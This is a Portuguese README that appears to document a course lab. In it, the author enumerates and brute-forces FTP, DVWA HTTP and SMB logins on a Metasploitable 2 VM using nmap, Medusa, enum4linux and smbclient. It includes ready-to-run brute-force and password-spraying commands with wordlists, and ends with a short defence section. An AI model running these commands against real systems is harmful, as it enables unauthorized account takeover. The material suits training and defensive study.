# Brute Force de Senhas com Medusa e Kali Linux

Documentei aqui o laboratório prático que fiz para um desafio da DIO. Testei enumeração, brute force e password spraying num ambiente fechado no VirtualBox, atacando uma VM Metasploitable 2 a partir do Kali Linux.

Rodei tudo numa rede Host-Only isolada, sem acesso externo.

## Ambiente e fluxo do lab

Subi duas VMs no Oracle VirtualBox na mesma rede Host-Only (`192.168.56.0/24`). O Kali Linux ficou como atacante. Na outra ponta, a Metasploitable 2 pegou `192.168.56.101`.

## Passo a passo

### 1. Reconhecimento e portas abertas

Abri checando meu IP com `ip a` e varrendo a sub-rede inteira para achar quem estava vivo. Achei o `192.168.56.101`. Mandei ping e chequei versão nas portas 21, 22, 80, 445 e 139.

```bash
ip a
sudo nmap -v -T5 -sS -PS 192.168.56.0/24
ping -c 3 192.168.56.101
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

### 2. Wordlists no terminal

Gerei `users.txt` e `pass.txt` com `echo -e`.

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
```

### 3. Brute force no FTP

`-h` serve para Indicar o Ip do alvo, `-U` para Indicar a Wordlists dee usuário, `-P` para a Wordlists de senha `users.txt`, e subi 6 threads (`-t 6`) no módulo `ftp`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

![Brute Force FTP com Medusa](Imagens/Foto2.png)

### 4. Teste no DVWA (HTTP) e os falsos positivos

Em seguida fui bater no login do DVWA (`/dvwa/login.php`) pelo módulo `http`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS&Login=^Login' \
  -m 'FAIL=Login failed' -t 6
```

Deu ruim. Na captura o Medusa marca `[SUCCESS]` em quase tudo (`user:msfadmin`, `user:password`, `admim:123456`, `root:123456`). Achei melhor usar o Hydra para isso.

![Teste Medusa módulo HTTP com falsos positivos](Imagens/Foto.png)

### 5. Enumeração SMB com enum4linux

Com o `enum4linux` coletei dados de NetBIOS e SMB do alvo e joguei a saída em `enum4_output.txt` para consultar com `less`.

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

![Enumeração com enum4linux](Imagens/Foto3.png)

### 6. Password spraying no SMB

Em vez de martelar dezenas de senhas em cima de uma conta só, o spraying joga poucas senhas batidas em vários usuários para tentar não acionar bloqueios.

```bash
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -t 2 -T 50 -M smbnt
```

### 7. Checando os compartilhamentos com smbclient

Para confirmar que a conta `msfadmin` realmente abria coisa ali, listei os compartilhamentos do `Samba 3.0.20-Debian`:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

![Listagem de compartilhamentos com smbclient](Imagens/Foto4.png)

## Como evitar esse tipo de ataque

Deixar senhas padrões tipo `msfadmin`, `123456` ou `password` facilita demais a vida de quem ataca. Travar a conta por um tempo após alguns erros e aplicar rate limiting por IP já segura boa parte do estrago, mas o ideal mesmo é exigir 2FA sempre que o serviço permitir.

## Referências

Usei os materiais do curso da [DIO](https://www.dio.me/), o manual no próprio terminal (`medusa -h`, `man medusa` e `nmap -h`) e o repositório do [DVWA](https://github.com/digininja/DVWA).
